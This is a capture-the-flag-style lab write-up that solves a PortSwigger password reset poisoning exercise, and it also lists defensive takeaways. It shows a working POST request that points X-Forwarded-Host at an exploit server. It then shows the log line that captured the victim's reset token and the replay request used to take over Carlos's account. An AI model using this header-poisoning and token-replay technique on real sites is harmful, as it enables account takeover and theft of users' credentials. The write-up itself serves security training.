# Password reset poisoning via middleware

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The reset endpoint built the absolute reset link from the `X-Forwarded-Host`
header. The recorded request set the header to the exploit server, and the
email sent to `carlos` produced a request in the exploit log with Carlos's
token. Opening that token with a new password allowed sign-in as Carlos.

## Defensive takeaways

- Build absolute links from a configured canonical host, not from request
  headers.
- Accept forwarding headers only from a trusted ingress proxy. Replace, do not
  append, the values that reach the application.
- Make reset tokens single-use and bind them to the account. A leaked token
  must expire before it can be replayed.

## Defensive references

- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Login query security review](../../../../defensive/playbooks/login-query-review.md)
- [Burp Suite HTTP history for traffic review](../../../../defensive/tools/burp-http-history.md)

<!-- /brain:report -->

> This lab is vulnerable to password reset poisoning. The user `carlos` will
> carelessly click on any links in emails that he receives. To solve the lab,
> log in to Carlos's account.
>
> You can log in to your own account using the following credentials:
> `wiener:peter`. Any emails sent to this account can be read via the email
> client on the exploit server.

---

## Map the reset flow

Request a reset for `wiener` and read the email. The link points at the
application host and carries `temp-forgot-password-token`. The application
therefore builds the host part of the link at request time.

### The link trusts a forwarding header

Password reset poisoning changes an input that the application uses to build
an absolute URL. Middleware commonly exposes headers such as
`X-Forwarded-Host` to the application. If the reset handler uses that value
without validation, the email can point at an attacker-controlled host. A
victim who opens the link sends the reset token to that host.

## Poison the reset link

Send the reset request for `carlos` and add `X-Forwarded-Host` with the exploit
server host.

```http
POST /forgot-password HTTP/1.1
Host: 0a47000f03afe85280f1e45900f0002b.web-security-academy.net
X-Forwarded-Host: exploit-0a11000f03a5e8938090e3a301570016.exploit-server.net

username=carlos
```

### The exploit log receives Carlos's token

The exploit server recorded a request from the victim client. The request path
contains the token that the application placed in the email link.

```bash
10.0.3.232      2026-12-10 15:42:18 +0000 "GET /forgot-password?temp-forgot-password-token=lmq5jyjvr8n24b30c935z7ygjboxprky HTTP/1.1" 404 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
```

The logged `404` shows that the request reached the exploit server, not the
application. The token in the query string is the value to replay.

## Replay the stolen token

Open your own reset link to load the form and capture the request. Replace the
token in the URL with Carlos's token from the exploit log, then submit a new
password.

```http
GET /forgot-password?temp-forgot-password-token=ptc932hcjjmbrpyxcn50x6mrvq6bqe1l HTTP/1.1
Host: 0a47000f03afe85280f1e45900f0002b.web-security-academy.net
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br, zstd
Connection: keep-alive
Referer: https://exploit-0a11000f03a5e8938090e3a301570016.exploit-server.net/
Cookie: session=J0kn2KFVfXSmfNNEDFSOVICnOEyKMF4Y
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: cross-site
Sec-Fetch-User: ?1
Priority: u=0, i
```

Change the token value to `lmq5jyjvr8n24b30c935z7ygjboxprky`, set a new
password and submit the form.

## Sign in as Carlos

The new password opened the victim's account page.

```text
My Account
Your username is: carlos
Your email is: carlos@carlos-montoya.net
```

## Lab completion

Sign-in as Carlos completed the lab.

## Related notes

- [Password reset and change flaws](../../../techniques/creds/password-reset-flaws.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Login query security review](../../../../defensive/playbooks/login-query-review.md)
